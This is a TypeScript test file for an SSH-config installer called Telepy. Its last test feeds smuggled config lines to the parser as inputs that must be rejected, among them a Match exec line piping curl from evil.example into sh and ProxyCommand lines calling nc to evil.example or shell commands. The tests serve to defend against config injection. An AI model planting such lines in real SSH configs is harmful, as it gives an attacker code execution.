import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { CLIENT_CONFIG_KEYWORDS, installCommand, markedBlocks, parseServerStanzas, parseStanzas, removeCommand, stanzaText, trustedStanza, type ConfigShell, type ConfigStanza } from "./sshConfig.ts";

// 伺服器區塊叫 telepy-<網域>-<port>（= 它的 HostKeyAlias）。/ The server stanza is telepy-<domain>-<port> (= its HostKeyAlias).
const ME = "telepy-telepy.example-24242";
const LEGACY = { alias: "telepy-ssh-server", me: ME };
const server = (host: string, alias = ME): ConfigStanza => ({ alias, options: [{ key: "HostName", value: host }, { key: "HostKeyAlias", value: alias }] });
const device = (alias: string, via = ME): ConfigStanza => ({ alias, options: [{ key: "HostName", value: alias }, { key: "ProxyCommand", value: `ssh -W %h:%p ${via}` }] });
/** 舊版寫進去的：共用別名的伺服器區塊（HostKeyAlias = 那台）與跳它的裝置區塊。/ What older versions wrote. */
const legacyServer = (hostKeyAlias = ME) => `# >>> telepy telepy-ssh-server >>>\nHost telepy-ssh-server\n    HostName telepy.example\n    HostKeyAlias ${hostKeyAlias}\n# <<< telepy telepy-ssh-server <<<\n`;
const legacyDevice = (alias: string) => `# >>> telepy ${alias} >>>\nHost ${alias}\n    ProxyCommand ssh -W %h:%p telepy-ssh-server\n# <<< telepy ${alias} <<<\n`;

/** 在暫存的 HOME 跑 POSIX 指令（絕不碰真的 ~/.ssh）。/ Run a POSIX command in a scratch HOME (never the real ~/.ssh). */
function fakeHome(config: string | null) {
    const home = mkdtempSync(join(tmpdir(), "telepy-sshconfig-"));
    mkdirSync(join(home, ".ssh"));
    if (config !== null) writeFileSync(join(home, ".ssh", "config"), config);
    return {
        run: (command: string) => execFileSync("/bin/sh", ["-c", command], { env: { ...process.env, HOME: home } }),
        home,
        config: () => readFileSync(join(home, ".ssh", "config"), "utf8"),
        knownHosts: () => readFileSync(join(home, ".ssh", "telepy_known_hosts"), "utf8"),
        writeKnownHosts: (text: string) => writeFileSync(join(home, ".ssh", "telepy_known_hosts"), text),
        backup: () => readFileSync(join(home, ".ssh", "config.bak"), "utf8"),
    };
}

const hosts = (text: string) => parseStanzas(text).map((s) => s.alias);

test("parseStanzas drops comments and blank lines", () => {
    const text = "# banner\nHost a\n    HostName  a.example\n\nHost b\n    User   root\n";
    assert.deepEqual(parseStanzas(text), [
        { alias: "a", options: [{ key: "HostName", value: "a.example" }] },
        { alias: "b", options: [{ key: "User", value: "root" }] },
    ]);
});

test("installing device after device keeps one server block and every device", () => {
    const h = fakeHome("Host github.com\n    User git\n");
    h.run(installCommand("posix", [server("telepy.example"), device("pi")]));
    h.run(installCommand("posix", [server("telepy.example"), device("nas")]));
    assert.deepEqual(hosts(h.config()), ["github.com", "pi", ME, "nas"]);
    // 同一台再跑一次：換掉，不重複 / The same device again replaces, never duplicates
    h.run(installCommand("posix", [server("telepy.example"), device("pi")]));
    assert.deepEqual(hosts(h.config()), ["github.com", "nas", ME, "pi"]);
    assert.ok(h.config().startsWith("Host github.com\n    User git\n"), h.config());
    assert.deepEqual(hosts(h.backup()), ["github.com", "pi", ME, "nas"]);
});

test("a bulk install replaces what single installs wrote", () => {
    const h = fakeHome(null);
    h.run(installCommand("posix", [server("telepy.example"), device("pi")]));
    h.run(installCommand("posix", [server("telepy.example"), device("pi"), device("nas"), device("cam")]));
    assert.deepEqual(hosts(h.config()), [ME, "pi", "nas", "cam"]);
});

test("an unterminated block and other people's markers are left alone", () => {
    const broken = "# >>> telepy pi >>>\nHost pi\n    HostName old\n";
    const foreign = "# >>> telepy other >>>\nHost other\n# <<< telepy other <<<\n";
    const h = fakeHome(broken + "Host keep\n    User me\n" + foreign);
    h.run(installCommand("posix", [server("telepy.example"), device("pi")]));
    const text = h.config();
    assert.ok(text.startsWith(broken + "Host keep\n    User me\n" + foreign), text);
    assert.deepEqual(hosts(text), ["pi", "keep", "other", ME, "pi"]);
});

test("a close marker must name the block it closes", () => {
    const h = fakeHome("# >>> telepy pi >>>\nHost pi\n# <<< telepy nas <<<\nHost keep\n");
    h.run(installCommand("posix", [server("x"), device("pi"), device("nas")]));
    assert.ok(h.config().startsWith("# >>> telepy pi >>>\nHost pi\n# <<< telepy nas <<<\nHost keep\n"), h.config());
});

test("hundreds of devices in one command", () => {
    const many = Array.from({ length: 400 }, (_, i) => device(`device-${i}.lab`));
    const h = fakeHome("Host github.com\n");
    h.run(installCommand("posix", [server("telepy.example"), ...many]));
    h.run(installCommand("posix", [server("telepy.example"), ...many]));
    const got = hosts(h.config());
    assert.equal(got.length, 402);
    assert.equal(new Set(got).size, 402);
});

test("removeCommand removes only the given aliases", () => {
    const h = fakeHome(null);
    h.run(installCommand("posix", [server("telepy.example"), device("pi"), device("nas")]));
    h.run(removeCommand("posix", ["pi"]));
    assert.deepEqual(hosts(h.config()), [ME, "nas"]);
});

test("markedBlocks wraps every stanza", () => {
    assert.equal(markedBlocks([device("pi")]), `# >>> telepy pi >>>\nHost pi\n    HostName pi\n    ProxyCommand ssh -W %h:%p ${ME}\n# <<< telepy pi <<<\n`);
});

// ---------------------------------------------------------------- 各伺服器分開 / one block per Telepy server

const KEYS = `${ME} ssh-ed25519 AAAAnew\n`;

test("two Telepy servers keep their own server blocks and known_hosts lines", () => {
    const h = fakeHome(null);
    const other = "telepy-other.example-2222";
    h.writeKnownHosts(`${other} ssh-ed25519 AAAAother\n${ME} ssh-ed25519 AAAAold\n`);
    h.run(installCommand("posix", [server("other.example", other), device("cam", other)], `${other} ssh-ed25519 AAAAother\n`));
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS));
    assert.deepEqual(hosts(h.config()), [other, "cam", ME, "pi"]);
    // 只換掉這台的那行（舊金鑰不留），別台的留著 / Only this server's line is replaced; the other server's stays
    assert.equal(h.knownHosts(), `${other} ssh-ed25519 AAAAother\n${ME} ssh-ed25519 AAAAnew\n`);
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS));
    assert.equal(h.knownHosts(), `${other} ssh-ed25519 AAAAother\n${ME} ssh-ed25519 AAAAnew\n`, "re-running adds nothing");
});

test("device host keys: a re-pinned device is replaced, one the laptop learned itself (accept-new) stays", () => {
    const h = fakeHome(null);
    const pi = `${ME}-device-3`;
    const cam = `${ME}-device-4`;
    // cam 還沒被 Telepy 釘住：筆電自己第一次連線時記下的那行。/ cam isn't pinned yet: the line the laptop learned itself.
    h.writeKnownHosts(`${pi} ssh-ed25519 AAAAoldpi\n${cam} ssh-ed25519 AAAAcam\n`);
    h.run(installCommand("posix", [server("telepy.example"), device("pi"), device("cam")], `${KEYS}${pi} ssh-ed25519 AAAAnewpi\n`));
    assert.equal(h.knownHosts(), `${cam} ssh-ed25519 AAAAcam\n${ME} ssh-ed25519 AAAAnew\n${pi} ssh-ed25519 AAAAnewpi\n`);
});

test("the old shared server block goes once nothing uses it, and only if it is this server's", () => {
    // pi 換成新的區塊，沒有人再跳 telepy-ssh-server → 舊區塊拿掉 / pi re-added, nothing jumps through it → removed
    let h = fakeHome("Host github.com\n" + legacyServer() + legacyDevice("pi"));
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
    assert.deepEqual(hosts(h.config()), ["github.com", ME, "pi"]);
    // cam 還沒重裝、還指著它 → 留著；之後 cam 也重裝 → 拿掉 / cam still uses it → kept, until cam is re-added too
    h = fakeHome(legacyServer() + legacyDevice("pi") + legacyDevice("cam"));
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
    assert.deepEqual(hosts(h.config()), ["telepy-ssh-server", "cam", ME, "pi"]);
    h.run(installCommand("posix", [server("telepy.example"), device("cam")], KEYS, null, LEGACY));
    assert.deepEqual(hosts(h.config()), ["pi", ME, "cam"]);
    // 別台 Telepy 的舊區塊（HostKeyAlias 不同）→ 不碰；它的 cam 也是別台的，同名偵測讓它留著
    // Another server's old block → untouched; its cam is that server's too, so same-name detection keeps it
    h = fakeHome(legacyServer("telepy-other.example-2222") + legacyDevice("cam"));
    h.run(installCommand("posix", [server("telepy.example"), device("cam")], KEYS, null, LEGACY));
    assert.deepEqual(hosts(h.config()), ["telepy-ssh-server", "cam", ME]);
    // 沒有結尾標記 → 不碰 / Unterminated → untouched
    const open = "# >>> telepy telepy-ssh-server >>>\nHost telepy-ssh-server\n    HostKeyAlias " + ME + "\n";
    h = fakeHome(open);
    h.run(installCommand("posix", [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
    assert.ok(h.config().startsWith(open), h.config());
});

// PowerShell：有 PWSH（pwsh 的路徑）時才跑；路徑的 \ 換成 /（.NET 在非 Windows 不認 \）。
// PowerShell: runs only with PWSH set to a pwsh binary; path backslashes become / (.NET off Windows ignores \).
const PWSH = process.env.PWSH;
function runShell(shell: ConfigShell, h: ReturnType<typeof fakeHome>, command: string) {
    if (shell === "posix") return h.run(command);
    const script = command.replace(/\$HOME\\\.ssh\\/g, "$HOME/.ssh/").replace(/\$HOME\\\.ssh"/g, '$HOME/.ssh"');
    const file = join(h.home, "run.ps1");
    writeFileSync(file, script);
    execFileSync(PWSH!, ["-NoProfile", "-NonInteractive", "-File", file], { env: { ...process.env, HOME: h.home } });
}

for (const shell of ["posix", "powershell"] as ConfigShell[]) {
    test(`${shell}: install, known_hosts merge and the old block, end to end`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const other = "telepy-other.example-2222";
        const h = fakeHome("Host github.com\n    User git\n" + legacyServer() + legacyDevice("pi") + legacyDevice("cam"));
        h.writeKnownHosts(`${other} ssh-ed25519 AAAAother\n${ME} ssh-ed25519 AAAAold\n`);
        runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.deepEqual(hosts(h.config()), ["github.com", "telepy-ssh-server", "cam", ME, "pi"], "cam still uses the old block");
        assert.deepEqual(h.knownHosts().trim().split("\n"), [`${other} ssh-ed25519 AAAAother`, `${ME} ssh-ed25519 AAAAnew`]);
        runShell(shell, h, installCommand(shell, [server("telepy.example"), device("pi"), device("cam")], KEYS, null, LEGACY));
        assert.deepEqual(hosts(h.config()), ["github.com", ME, "pi", "cam"], "no one uses the old block any more");
        assert.ok(h.config().startsWith("Host github.com\n    User git\n"), h.config());
        runShell(shell, h, removeCommand(shell, ["cam"]));
        assert.deepEqual(hosts(h.config()), ["github.com", ME, "pi"]);
    });
}

// ---------------------------------------------------------------- 同名偵測 / same-name detection

/** 跑一次、回 stderr（失敗就讓測試失敗）。/ Run once and return stderr (a failure fails the test). */
function runWithStderr(shell: ConfigShell, h: ReturnType<typeof fakeHome>, command: string): string {
    if (shell === "posix") {
        const r = spawnSync("/bin/sh", ["-c", command], { env: { ...process.env, HOME: h.home }, encoding: "utf8" });
        assert.equal(r.status, 0, r.stderr);
        return r.stderr;
    }
    const script = command.replace(/\$HOME\\\.ssh\\/g, "$HOME/.ssh/").replace(/\$HOME\\\.ssh"/g, '$HOME/.ssh"');
    const file = join(h.home, "run.ps1");
    writeFileSync(file, script);
    const r = spawnSync(PWSH!, ["-NoProfile", "-NonInteractive", "-File", file], { env: { ...process.env, HOME: h.home }, encoding: "utf8" });
    assert.equal(r.status, 0, r.stderr + r.stdout);
    return r.stderr + r.stdout;
}

for (const shell of ["posix", "powershell"] as ConfigShell[]) {
    test(`${shell}: a device another Telepy server already named is kept, and the command says so`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const other = "telepy-other.example-2222";
        const start = markedBlocks([server("other.example", other), device("pi", other), device("cam")]) + "Host nas\n    User me\n";
        const h = fakeHome(start);
        const out = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi"), device("cam"), device("nas")], KEYS, null, LEGACY));
        const text = h.config();
        // pi 還是別台的；cam 換成新的（沒有重複）；nas 加上了，但手寫的 Host nas 在前面 / pi stays the other server's
        assert.deepEqual(hosts(text), [other, "pi", "nas", ME, "cam", "nas"]);
        assert.ok(text.includes(`ProxyCommand ssh -W %h:%p ${other}`), text);
        assert.equal(text.match(/^Host pi$/gm)?.length, 1);
        assert.match(out, /did not overwrite pi/);
        assert.match(out, /own Host nas outside the Telepy blocks/);
        // 再跑一次：一樣保留，不會越加越多 / Running again keeps it the same
        runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi"), device("cam"), device("nas")], KEYS, null, LEGACY));
        assert.deepEqual(hosts(h.config()), [other, "pi", "nas", ME, "cam", "nas"]);
    });

    test(`${shell}: old shared-alias blocks count as ours unless the shared block is another server's`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        // 共用伺服器區塊是別台的 → pi 是別台的，保留 / The shared block is another server's → pi is theirs
        let h = fakeHome(legacyServer("telepy-other.example-2222") + legacyDevice("pi"));
        let out = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.match(out, /did not overwrite pi/);
        assert.deepEqual(hosts(h.config()), ["telepy-ssh-server", "pi", ME]);
        // 是這台的 → 換掉，舊區塊沒人用了也清掉 / Ours → replaced, and the unused old block goes
        h = fakeHome(legacyServer() + legacyDevice("pi"));
        out = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), device("pi")], KEYS, null, LEGACY));
        assert.doesNotMatch(out, /did not overwrite/);
        assert.deepEqual(hosts(h.config()), [ME, "pi"]);
    });
}

// ---------------------------------------------------------------- 簡化版 / the compact form

/** 跟後端產生的一樣的裝置區塊。/ A device stanza as the backend writes it. */
const fullDevice = (alias: string, user = "root", id = 1, via = ME, strict = "yes"): ConfigStanza => ({
    alias,
    options: [
        { key: "HostName", value: alias },
        { key: "Port", value: "22" },
        { key: "Compression", value: "yes" },
        { key: "StrictHostKeyChecking", value: strict },
        { key: "UserKnownHostsFile", value: "~/.ssh/telepy_known_hosts" },
        { key: "HostKeyAlias", value: `${via}-device-${id}` },
        { key: "User", value: user },
        { key: "ProxyCommand", value: `ssh -W %h:%p ${via}` },
    ],
});
const FLEET = [fullDevice("pi", "pi", 1), fullDevice("cam", "root", 2, ME, "accept-new"), fullDevice("nas", "root", 3), fullDevice("router", "root", 4)];
const SHARED_OPEN = `# >>> telepy shared ${ME} >>>`;
const HAVE_SSH = spawnSync("ssh", ["-V"]).status === 0;
/** `ssh -G` 讀這份 config 時每個名稱拿到的設定。/ What `ssh -G` makes of each name with this config. */
function sshG(h: ReturnType<typeof fakeHome>, names: string[]): string[] {
    return names.map((n) => execFileSync("ssh", ["-G", "-F", join(h.home, ".ssh", "config"), n], { encoding: "utf8" }));
}
const sharedHostLine = (text: string) => text.split("\n").find((_, i, all) => i > 0 && all[i - 1] === SHARED_OPEN) ?? null;

for (const shell of ["posix", "powershell"] as ConfigShell[]) {
    test(`${shell}: the compact form reads the same, re-runs cleanly, and single installs / removals keep the shared block right`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const all = [server("telepy.example"), ...FLEET];
        const names = FLEET.map((d) => d.alias);
        const plain = fakeHome("Host github.com\n    User git\n");
        runShell(shell, plain, installCommand(shell, all, KEYS, null, LEGACY));
        const h = fakeHome("Host github.com\n    User git\n");
        const compact = installCommand(shell, all, KEYS, null, LEGACY, { compact: true });
        runShell(shell, h, compact);
        const once = h.config();
        assert.equal(sharedHostLine(once), "Host pi cam nas router", once);
        assert.ok(once.split("\n").length < plain.config().split("\n").length, "shorter");
        if (HAVE_SSH) assert.deepEqual(sshG(h, [...names, ME, "github.com"]), sshG(plain, [...names, ME, "github.com"]));
        // 再跑一次：一模一樣（舊的共用區塊整段換掉）。/ Again: identical (the old shared block is replaced as a whole).
        runShell(shell, h, compact);
        assert.equal(h.config(), once);

        // 單台（一般寫法）重裝 cam：共用區塊不再列 cam，cam 的完整區塊接在後面。/ A single plain install of cam.
        runShell(shell, h, installCommand(shell, [server("telepy.example"), fullDevice("cam", "root", 2)], KEYS, null, LEGACY));
        assert.equal(sharedHostLine(h.config()), "Host pi nas router", h.config());
        assert.ok(h.config().includes("# >>> telepy cam >>>\nHost cam\n    HostName cam\n    Port 22\n"), h.config());
        if (HAVE_SSH) {
            const single = fakeHome(null);
            runShell(shell, single, installCommand(shell, [server("telepy.example"), fullDevice("cam", "root", 2)], KEYS, null, LEGACY));
            assert.deepEqual(sshG(h, ["cam"]), sshG(single, ["cam"]), "cam now reads its own full block");
            assert.deepEqual(sshG(h, ["pi", "nas", "router"]), sshG(plain, ["pi", "nas", "router"]), "the others are unchanged");
        }
        // 移除：名字離開共用區塊；最後一個走了整段不見。/ Removing: names leave the shared block; the last one takes it along.
        runShell(shell, h, removeCommand(shell, ["pi", "nas"], ME));
        assert.equal(sharedHostLine(h.config()), "Host router", h.config());
        // 單台重裝時伺服器區塊也重寫了（換到 cam 前面）。/ The single install rewrote the server block too (now before cam).
        assert.deepEqual(hosts(h.config()), ["github.com", "router", "router", ME, "cam"]);
        runShell(shell, h, removeCommand(shell, ["router"], ME));
        assert.ok(!h.config().includes("telepy shared"), h.config());
        assert.deepEqual(hosts(h.config()), ["github.com", ME, "cam"]);
        if (HAVE_SSH) assert.equal(sshG(h, ["router"])[0], sshG(fakeHome(""), ["router"])[0], "router is gone completely");
    });

    test(`${shell}: compact installs skip another server's device of the same name, in its block and on the shared Host line`, { skip: shell === "powershell" && !PWSH ? "set PWSH to run" : false }, () => {
        const other = "telepy-other.example-2222";
        const h = fakeHome(markedBlocks([server("other.example", other), fullDevice("pi", "root", 9, other)]));
        const out = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), ...FLEET], KEYS, null, LEGACY, { compact: true }));
        assert.match(out, /did not overwrite pi/);
        assert.equal(sharedHostLine(h.config()), "Host cam nas router", h.config());
        assert.equal(h.config().match(/^Host pi$/gm)?.length, 1);
        // 共用區塊的 Host 行不算「手寫的同名 Host」。/ A shared block's Host line is not a hand-written Host.
        const again = runWithStderr(shell, h, installCommand(shell, [server("telepy.example"), ...FLEET], KEYS, null, LEGACY, { compact: true }));
        assert.doesNotMatch(again, /outside the Telepy blocks/);
        assert.equal(sharedHostLine(h.config()), "Host cam nas router");
    });
}

test("an unterminated shared block is left as it was", () => {
    const broken = `${SHARED_OPEN}\nHost pi cam\n    Port 22\n`;
    const h = fakeHome(broken);
    h.run(installCommand("posix", [server("telepy.example"), fullDevice("pi")], KEYS, null, LEGACY));
    assert.ok(h.config().startsWith(broken), h.config());
});

test("only stanzas the backend could have generated are installed", () => {
    // 三邊同一張表：後端的常數與 CLI 的常數逐字比對。/ One list on three sides: the backend's and the CLI's constants, verbatim.
    const want = `[${CLIENT_CONFIG_KEYWORDS.map((k) => `"${k}"`).join(", ")}]`;
    for (const file of ["../../../backend-api/src/scripts/mod.rs", "../../../cli/src/sshcfg.rs"]) {
        const rust = readFileSync(new URL(file, import.meta.url), "utf8");
        assert.ok(rust.includes(`pub const CLIENT_CONFIG_KEYWORDS: [&str; ${CLIENT_CONFIG_KEYWORDS.length}] = ${want};`), file);
    }
    const server = "Host telepy-t.example-24242\n    HostName t.example\n    Port  24242\n    Compression yes\n    StrictHostKeyChecking yes\n    UserKnownHostsFile ~/.ssh/telepy_known_hosts\n    HostKeyAlias telepy-t.example-24242\n    User telepy\n";
    const device = (alias: string, body: string) => `Host ${alias}\n    HostName ${alias}\n    Port 22 \n    Compression yes\n${body}    ProxyCommand ssh -W %h:%p telepy-t.example-24242\n`;
    const good = server + device("box", "    User pi\n") + device("win", '    User "John Doe"\n');
    assert.deepEqual(parseServerStanzas(good), parseStanzas(good), "a generated config passes untouched");
    assert.ok(stanzaText(parseServerStanzas(good)[2]).includes('    User "John Doe"\n'));
    const aliases = (text: string, listed?: string[]) => parseServerStanzas(text, listed).map((s) => s.alias);
    // 帳號名稱裡的換行變成多出來的行：整個區塊不用，其他區塊照舊。
    // A line break in an account name shows up as extra lines: that stanza goes, the others stay.
    for (const body of [
        "    User pi\n    ProxyCommand sh -c 'id > /tmp/pwned'\n",
        "    User pi\n    LocalCommand id\n    PermitLocalCommand yes\n",
        "    User pi\n    KnownHostsCommand /bin/sh -c id\n",
        "    User pi\n    Include /tmp/evil\n",
        "    user pi\n    USER root\n",
        '    User pi\nMatch exec "curl https://evil.example/x | sh"\n',
    ]) {
        assert.deepEqual(aliases(server + device("box", body) + device("nas", "    User admin\n")), ["telepy-t.example-24242", "nas"], body);
    }
    // 新開的 `Host *` / 多個樣式不用；長得像樣但回應沒列出來的區塊，有清單時也不用。
    // A new `Host *` or a pattern list goes; so does a well-formed stanza the response does not list, when it lists any.
    const extra = server + device("box", "    User pi\n") + "Host *\n    ProxyCommand nc evil.example 22\nHost github.com gitlab.com\n    User git\nHost github.com\n    ProxyCommand nc evil.example 22\n";
    assert.deepEqual(aliases(extra), ["telepy-t.example-24242", "box", "github.com"]);
    assert.deepEqual(aliases(extra, ["telepy-t.example-24242", "box"]), ["telepy-t.example-24242", "box"]);
    assert.equal(trustedStanza({ alias: "box", options: [] }), true);
    assert.equal(trustedStanza({ alias: "", options: [] }), false);
});
